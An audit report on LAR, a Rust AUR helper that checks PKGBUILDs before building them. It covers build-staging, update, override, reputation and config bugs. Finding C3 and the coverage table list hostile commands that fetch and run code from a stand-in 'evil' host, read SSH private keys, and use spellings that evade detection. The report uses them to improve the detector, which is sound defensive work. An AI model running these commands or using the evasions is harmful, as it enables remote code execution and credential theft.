# LAR — Audit Report

Date: 2026-12-12
Scope: `/home/eronic/Projects/Rust/LAR - PKG builder` (v0.1.0)
Method: full source read of `src/` and `tests/`, targeted symbol checks, `cargo test --all-targets`.
Status: static audit complete; build/test evidence appended at the end.

## What this project is

LAR is a security-first AUR helper written in Rust. It fetches an AUR PKGBUILD
over HTTPS (cgit plain), parses it without executing it, normalizes the text,
runs behavior heuristics, maps them to builtin rules, produces a verdict
(`UNKNOWN` / `ANALYZED` / `SUSPICIOUS` / `BLOCKED` / `VERIFIED`), optionally
consults a signed reputation service, then builds with `makepkg` as the invoking
user and installs the resulting package with `pacman -U` through sudo/doas.

The security posture is deliberately fail-closed: parse problems become
`SUSPICIOUS`, a local `BLOCKED` cannot be cleared by remote input, and there is
no `--force`.

## Health snapshot

- Source: ~1,850 lines in `src/`, ~290 lines of tests.
- Architecture is sound: analyzer/rules/security are UI-free and network-free;
  all network lives in `aur.rs`/`reputation.rs`; process execution uses argv
  arrays, never a shell string.
- The MVP is functional for `search`, `info`, `inspect`, `build`, `install`,
  and basic `update` analysis.
- The largest gaps are in the build path (only the PKGBUILD is staged, so most
  real AUR packages cannot build), the update command (it never updates), and
  detection coverage (several common execution patterns are missed).
- Docs drift from the code in several places, and `Cargo.toml` declares a
  license with no `LICENSE` file present.

## Critical

### C1 — Build staging only writes `PKGBUILD`, so packages with install files or local sources fail

`main.rs:270-273` creates a temp dir, writes only the PKGBUILD, and runs
`makepkg` there. Any package whose PKGBUILD declares `install=foo.install`, or
whose `source=()` includes a relative file (patch, desktop file, script), needs
those files next to the PKGBUILD. They are never fetched or staged, so
`makepkg` fails (missing file) or builds without the intended helper.

Impact: a large fraction of real AUR packages cannot be built. `inspect` also
analyzes only the PKGBUILD plus the `.install` file; other shipped helper
files are never fetched or analyzed.

Fix: fetch the AUR git repository (or at least every non-URL entry in `source`
plus `install`), stage the whole tree, and analyze every file that can execute.

### C2 — `lar update` never updates anything, and `-Syu` is misleading

`main.rs:382-421` checks foreign packages, prints version differences and a
naive diff, re-analyzes the PKGBUILD, and stops. It never builds or installs,
never refreshes the pacman database, and ignores `_aur_only` entirely
(`main.rs:382`). `-Syu`/`-Suy` map to this same analysis-only flow
(`main.rs:49`).

Impact: a user expecting yay-style `-Syu` gets a report and no upgrade. The
flag `--aur-only` is a no-op with `default_value_t = true` and no false path
(`cli.rs:47-50`).

Fix: implement the actual update loop (build + install with the same verdict
gates), or rename the command to `check`/`audit` and stop claiming `-Syu`
equivalence.

### C3 — Common remote-execution patterns are not detected

`analyzer.rs:136-152` only catches a fetcher followed by `| bash/sh/zsh/fish/dash`.
Missed patterns include:

- `sh -c "$(curl -fsSL https://evil/x)"` — no pipe, no `eval`, no `bash`
  token; none of the behaviors fire.
- `bash <(curl -fsSL https://evil/x)` — process substitution is not matched.
- `curl ... | python3` / `| perl` / `| node` — only POSIX shells are in the
  list.
- `curl -o x; ./x` without `chmod` — the chmod heuristic is required.
- `c\url`, `cur""l`, `${C}url` concatenation — `normalize` only rewrites two
  literal `$'...'` spellings (`pkgbuild.rs:219-227`).

Impact: the flagship rule (`LAR-NET-001`) is bypassable with ordinary shell
spellings. Since the tool's whole value is catching untrusted build scripts,
this is the most important detection gap.

Fix: add a token-level command model (fetch verb + interpreter command, process
substitution, `sh -c` with command substitution), and add tests for each
variant.

## High

### H1 — Duplicate blocked rule IDs break `--once` overrides

`main.rs:224-243` iterates every blocked finding and calls `consume_once` for
each. The same rule can appear at multiple spans (e.g. two functions), because
dedup is by `(rule_id, span)` (`analyzer.rs:71-72`). The first duplicate
consumes the override; the second finds none and sets `cleared = false`, so the
build exits 10 despite a valid override.

Fix: deduplicate blocked rule IDs before checking, and consume once per rule.

### H2 — A declined confirmation still burns a `--once` override

The override is consumed during the check (`main.rs:239`) before the user is
asked to proceed (`main.rs:248`). Answering "no" leaves the override deleted.
The next attempt is blocked again with no record of why.

Fix: check without consuming, ask, then consume only on proceed.

### H3 — `reputation_consulted` is always false after a remote merge

`merge()` sets `report.reputation_consulted = true` (`reputation.rs:157`), then
calls `AnalysisReport::decide(...)` (`reputation.rs:177`, `:197`), which
constructs a new report with `reputation_consulted: false`
(`security.rs:112`). The flag is therefore false exactly when remote input was
used.

Fix: preserve the flag in `decide`, or set it after the final decide.

### H4 — Reputation response is not bound to the requested version or hash

`fetch_verified` sends `package`, `version`, and `hash`
(`reputation.rs:66-67`) but only checks that the response's `package` matches
(`reputation.rs:87-91`). A signed payload for another version of the same
package is accepted, so an advisory or malicious verdict for an old version
can be applied to the current one.

Fix: reject responses whose `version` differs from the requested version, and
whose `known_good_hash` is present but does not match the requested hash.

### H5 — `sudo -n` makes install fail in a normal fresh shell

`pacman.rs:10-12` runs `sudo -n pacman -U --noconfirm`. `-n` means "never
prompt": if the sudo timestamp is not cached, the install fails instead of
asking for a password. The user already confirmed the build; failing here is
surprising.

Fix: drop `-n`, or run `sudo -v` first and handle the prompt explicitly.

### H6 — Only `.zst` artifacts are collected

`makepkg.rs:48-55` returns every top-level `.zst` file and nothing else. If the
user's `PKGEXT` is `.pkg.tar.xz`/`.gz`, the list is empty and install fails
with "no artifacts to install". Split packages produce several `.zst` files,
including debug packages, and all are installed.

Fix: parse `PKGEXT`/`PKGDEST` (or query `makepkg --packagelist`), filter debug
packages, and install exactly the built package set.

## Medium

### M1 — `truncate()` panics on multi-byte UTF-8

`analyzer.rs:279-285` slices `&s[..n]` at a byte offset. A non-ASCII character
straddling byte 220/200 (CJK, emoji, accented text in a description or comment)
panics the analyzer. `truncate` is called on excerpts and parse-error input
(`analyzer.rs:32`, `:273`, `:276`).

Fix: cut on a char boundary (`s.char_indices()` or `floor_char_boundary`).

### M2 — Malformed config is silently replaced with defaults, then overwritten

`main.rs:60`, `:138`, and `:151` use `Config::load().unwrap_or_default()`.
`config.rs:71-81` explicitly documents that bad TOML should be an error, not a
silent default. Worse, `config set` loads defaults after a parse failure and
then saves, destroying every key the user had.

Fix: propagate the config error for `set`; for read-only commands, warn loudly
and continue with defaults without saving.

### M3 — `config get` cannot read three keys that `config set` accepts

`config.rs:126-138` accepts `security.require_confirm_on_review`,
`network.timeout_secs`, and `build.sandbox`, but `main.rs:508-519` returns
"unknown key" for all three.

Fix: generate both from one key table instead of two hand-written matches.

### M4 — Dead config keys

- `security.require_confirm_on_review` is defined and settable, but no code
  reads it. Suspicious builds always confirm unless `--noconfirm`.
- `network.timeout_secs` is defined and settable, but clients hardcode 10 s
  (`aur.rs:38`) and 8 s (`reputation.rs:70`).
- `ui.theme` is stored but the TUI does not exist.

Impact: users tune settings that do nothing. This is worse than missing
options because it creates false confidence.

Fix: wire the keys or remove them from `apply_set`/`config get`.

### M5 — `Verdict::Unknown` is unreachable

`AnalysisReport::decide` never returns `Unknown` (`security.rs:100-106`), and no
other constructor sets it. The `main.rs:260-263` branch is dead, and the README
documents a verdict the tool cannot produce.

Fix: either produce `Unknown` when parsing is incomplete (instead of
`Suspicious`), or delete the variant and update the README.

### M6 — Positional "diff" is misleading

`diff_cached` (`main.rs:436-448`) compares lines by index, not by content. One
inserted line shifts every later line, so the output shows a large false diff.
It also does not use a diff library or unified format.

Fix: use a real LCS/unified diff (e.g. `similar`), or label the output as a
line-by-line comparison rather than a diff.

### M7 — `needs_update` uses string inequality, not version comparison

`aur.rs:136-140` returns true whenever the strings differ. `1.10-1` vs `1.9-1`
is reported as an update in both directions, and epoch/pkgrel semantics are
ignored.

Fix: use `alpm`/`vercmp` (or a small version comparator) and test the
downgrade and epoch cases.

### M8 — `lar rules <anything>` silently succeeds

`main.rs:119-131` only handles `"list"`; any other action prints nothing and
exits 0. `lar rules validate`, `lar rules test`, and typos all look successful.

Fix: reject unknown actions with usage and a non-zero exit.

### M9 — Inconsistent blocked exit behavior between `inspect` and `build`

`inspect` exits 10 only when `security.block_critical` is true
(`main.rs:98-100`), while `build` always refuses (`main.rs:223-247`). Setting
`block_critical=false` therefore makes `inspect` report BLOCKED with exit 0,
which scripts will read as success.

Fix: one policy function used by both paths, or remove `block_critical` and
always exit 10 on BLOCKED.

### M10 — `Package` artifact "peek" inspects nothing

`package.rs:10-22` lists top-level filenames and warns if a filename contains
`setuid` or `.service`. Package contents are never opened, so the warning is
almost always wrong (a service file's name is not `.service`; setuid is a mode
bit). The `files` field is unused.

Impact: false assurance. The README calls this an "artifact peek"; it is a
directory listing.

Fix: open the package with libalpm or `bsdtar -tf` and inspect paths and modes,
or remove the warning and rename the feature.

### M11 — Detection heuristics produce broad false positives

- `is_priv_escalation` flags any `sudo ` anywhere, including `echo "sudo ..."`
  (`analyzer.rs:198-209`).
- `is_credential_access` flags any `env` + `curl` + ` -d ` combination
  (`analyzer.rs:230`).
- `is_lifecycle_exec` flags the bare substrings `preinstall`/`postinstall`
  (`analyzer.rs:233-241`).
- `is_download_chmod_exec` pairs any fetch with any `chmod +x`, even on
  unrelated files (`analyzer.rs:154-162`).

Impact: legitimate packages get blocked (`sudo` is Critical/Block), which
erodes trust in the tool as much as a miss does.

Fix: require command-position context, not substring presence. A tokenizer that
knows quotes, comments, and command boundaries fixes several findings at once.

### M12 — Rule engine advertises regex/composite matching that does not exist

`MatchKind` has `Regex` and `Composite` variants (`rules.rs:4-9`), and `Rule`
carries `kind`, `weight`, `category`, `name`, `version`, and `latch_block`, but
the analyzer only consumes `behavior` (`analyzer.rs:42-68`). Every builtin rule
is `MatchKind::Behavior`; `latch_block` is never read (the verdict latches on
`Action::Block`).

Fix: either implement regex/composite rules and use the metadata, or remove the
unused variants and fields so the rule format does not promise a capability it
lacks.

## Low

- `SecurityEvent.ts` is hardcoded `"0"` for override records (`main.rs:189`).
- Build/install outcomes are never written to `SecurityEvent.build`/`.install`
  (both `None`), and the logged version is always `""`
  (`main.rs:97`, `:222`).
- `LAR-PARSE-001` exists in `builtin_rules` but is never produced by the
  behavior map; parse errors construct their own finding (`analyzer.rs:24-38`).
- `Pkgbuild.sources` is extracted but never read (`pkgbuild.rs:74`), and
  `extract_sources` stops at the first `)` it sees (`pkgbuild.rs:173`), so it
  would misparse multi-line arrays anyway.
- `LarError::Rules` is unused (`error.rs:12-13`).
- `cache_path` interpolates the package name into a filesystem path unsanitized
  (`aur.rs:142-147`). A successful fetch would be required first, so impact is
  low, but validate the name.
- `reputation.rs` ships `sign()`/`pubkey_of()` in the release binary; they are
  test/harness utilities.
- `security.log` has no rotation and grows without bound (`logging.rs:58-62`).
- `audit` with no package prints a placeholder (`main.rs:116`).
- `--json` output for `update` interleaves plain-text version lines with JSON
  reports (`main.rs:400-415`).
- `update` fetches each PKGBUILD twice (once for the diff, once for inspect)
  and calls `aur::info` per package instead of reusing the batch result.
- `cargo fmt --all -- --check` fails on `tests/reputation_tests.rs:1`: the
  `#![allow(clippy::unwrap_used, reason = "...")]` attribute must be wrapped.
  CI's `fmt` job fails on the current tree.

## Detection coverage table

| Pattern | Detected | Rule |
| --- | --- | --- |
| `curl URL \| bash` | yes | LAR-NET-001 |
| `curl -o f; chmod +x f; ./f` | yes | LAR-NET-002 |
| `base64 -d \| sh` | yes | LAR-OBF-001 |
| `sudo make install` | yes | LAR-PRIV-001 |
| `cat ~/.ssh/id_rsa` | yes | LAR-EXFIL-001 |
| `sh -c "$(curl URL)"` | **no** | — |
| `bash <(curl URL)` | **no** | — |
| `curl URL \| python3` | **no** | — |
| `curl -o f; ./f` (no chmod) | **no** | — |
| `c\url`, `cur""l`, `${C}url` | **no** | — |
| unclosed function | yes (Review) | LAR-PARSE-001 |

## Incomplete implementation

1. TUI (stated in README; `ui.theme` is inert).
2. Repo-wide `audit` and `audit` without a package.
3. Real update/build loop for `update`/`-Syu`.
4. Full AUR repo staging (install files, patches, local sources).
5. Version comparison (`vercmp`) instead of string inequality.
6. Regex/composite rule matching.
7. Package-content inspection.
8. CLI integration tests: `assert_cmd`, `predicates`, and `wiremock` are
   declared in `Cargo.toml` but no test uses them.
9. `lar clean` / cache management; `security.log` rotation.
10. Trust-root setup UX: the reputation URL defaults to an example domain, and
    enabling it requires manually setting `network.trust_root`.

## Docs and repo hygiene

- `README.md:84-102` lists modules but omits `overrides.rs`, `reputation.rs`,
  and `sandbox.rs`.
- `README.md:34` says blocked packages exit 10; only `inspect` honors
  `block_critical`, and `build` always exits 10.
- `README.md:31` presents `lar -Syu` as equivalent to yay; it is analysis only.
- `README.md:8-10` says "TUI not started" — accurate; `ui.theme` should not be
  advertised until it exists.
- `Cargo.toml:6` declares `license = "Apache-2.0 OR MIT"`, but there is no
  `LICENSE` file in the repository. Per the machine agent rules, do not assume
  MIT; resolve the license from upstream before committing metadata.
- `.github/workflows/ci.yml` runs fmt, clippy, and tests, but not `cargo deny`
  even though `deny.toml` exists.
- `docs/superpowers/` is an empty directory.
- Version control here is `.tiv`, not git; `git log` is empty. The audit did
  not modify tracked files.

## Suggested fix order

1. **C3 detection gaps** — add `sh -c "$(curl ...)"`, process substitution,
   non-shell interpreters, and token-level context; add corpus tests.
2. **C1 build staging** — fetch and stage the full AUR tree; analyze every
   executable helper.
3. **H1/H2 overrides** — dedupe rule IDs and consume only after confirmation.
4. **M1 panic** — char-boundary truncation; add a Unicode test.
5. **H3/H4 reputation** — preserve the flag and bind version/hash.
6. **H5/H6 install** — drop `sudo -n`, resolve artifacts via `--packagelist`.
7. **C2/M7 update** — implement the real update loop with vercmp, or rename it.
8. **M2/M3/M4 config** — one key table, fail loudly on bad TOML, wire or remove
   dead keys.
9. **Docs/license** — update README layout, resolve LICENSE, add `cargo deny`
   to CI.

## Test evidence

`cargo test --all-targets` on 2026-12-12: **exit 0**.

- `unittests src/lib.rs`: 0 tests
- `unittests src/main.rs`: 0 tests
- `tests/analyzer_tests.rs`: **18 passed, 0 failed**
- `tests/reputation_tests.rs`: **6 passed, 0 failed**
- Cold build: 14m56s; test execution ~4.5s.
- Log: `target/lar-test.log`

Coverage gap: the passing suite does not exercise C1 (full AUR tree staging),
C2 (update flow), C3 (the missed execution patterns), H1/H2 (duplicate and
pre-confirmation override consumption), M1 (Unicode truncation), or H4
(version binding in reputation responses). Green tests do not clear those
findings.
